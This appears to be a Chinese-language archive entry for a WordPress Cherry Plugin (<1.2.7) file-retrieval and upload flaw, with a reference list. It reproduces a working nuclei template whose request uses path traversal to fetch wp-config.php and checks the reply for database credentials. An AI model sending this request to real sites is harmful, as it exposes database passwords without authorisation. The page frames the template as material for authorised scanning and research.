---
title: 'cherry-file-download: Cherry Plugin < 1.2.7 - Arbitrary File Retrieval and File Upload'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Cherry Plugin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/cherry-file-download.yaml
biupoc_url: https://poc.biu.life/ti/ReqrM-o0fxp4pP9cK9EMCZdnIK3b3ms8CH9zvyWqe8CGao5yhw0eJATEXFkQNCdE8t0uCWvbQxEaOnMv5tGDUo80cvHXhLs24EktWbgJ9LjHu-Yu42OUbvI0L0wekTCGwZA
references:
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/cherry-file-download.yaml
- https://wpscan.com/vulnerability/90034817-dee7-40c9-80a2-1f1cd1d033ee/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/cherry-plugin/cherry-plugin-127-arbitrary-file-upload
- https://vulners.com/wpexploit/WPEX-ID:90034817-DEE7-40C9-80A2-1F1CD1D033EE
- https://support.alertlogic.com/hc/en-us/articles/115003048083-WordPress-CMS-Cherry-Plugin-Arbitrary-File-Upload-RCE
- https://github.com/CherryFramework/cherry-plugin/issues/6
- https://www.pluginvulnerabilities.com/2016/06/22/old-vulnerability-report-arbitrary-file-viewing-vulnerability-in-cherry-plugin/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-cherry-multiple-vulnerabilities-1-2-6/
---

# cherry-file-download: Cherry Plugin < 1.2.7 - Arbitrary File Retrieval and File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ReqrM-o0fxp4pP9cK9EMCZdnIK3b3ms8CH9zvyWqe8CGao5yhw0eJATEXFkQNCdE8t0uCWvbQxEaOnMv5tGDUo80cvHXhLs24EktWbgJ9LjHu-Yu42OUbvI0L0wekTCGwZA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Cherry Plugin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress plugin Cherry < 1.2.7 contains an unauthenticated file upload and download vulnerability, allowing attackers to upload and download arbitrary files. This could result in attacker uploading backdoor shell scripts or downloading the wp-config.php file.

## PoC

```yaml
id: cherry-file-download

info:
  name: Cherry Plugin < 1.2.7 - Arbitrary File Retrieval and File Upload
  author: 0x_Akoko
  severity: high
  description: WordPress plugin Cherry < 1.2.7 contains an unauthenticated file upload and download vulnerability, allowing attackers to upload and download arbitrary files. This could result in attacker uploading backdoor shell scripts or downloading the wp-config.php file.
  reference:
    - https://wpscan.com/vulnerability/90034817-dee7-40c9-80a2-1f1cd1d033ee
    - https://github.com/CherryFramework/cherry-plugin
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 1
  tags: wordpress,wp-plugin,lfi,wpscan,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/cherry-plugin/admin/import-export/download-content.php?file=../../../../../wp-config.php'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100f360fcb19373f394d0a28000877b5b4271fa663945fadb9fdf2e6396a1daed4202201f0bfd5315a70332e01b954ef7c58800f68fb158d91457dae71f5e358e15760b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cherry-file-download-cherry-plugin-1-2-7-arbitrary-file-retrieval-and-file-upload.yaml`](../../pocs/2025/2025_cherry-file-download-cherry-plugin-1-2-7-arbitrary-file-retrieval-and-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/cherry-file-download.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/cherry-file-download.yaml
- https://wpscan.com/vulnerability/90034817-dee7-40c9-80a2-1f1cd1d033ee/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/cherry-plugin/cherry-plugin-127-arbitrary-file-upload
- https://vulners.com/wpexploit/WPEX-ID:90034817-DEE7-40C9-80A2-1F1CD1D033EE
- https://support.alertlogic.com/hc/en-us/articles/115003048083-WordPress-CMS-Cherry-Plugin-Arbitrary-File-Upload-RCE
- https://github.com/CherryFramework/cherry-plugin/issues/6
- https://www.pluginvulnerabilities.com/2016/06/22/old-vulnerability-report-arbitrary-file-viewing-vulnerability-in-cherry-plugin/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-cherry-multiple-vulnerabilities-1-2-6/
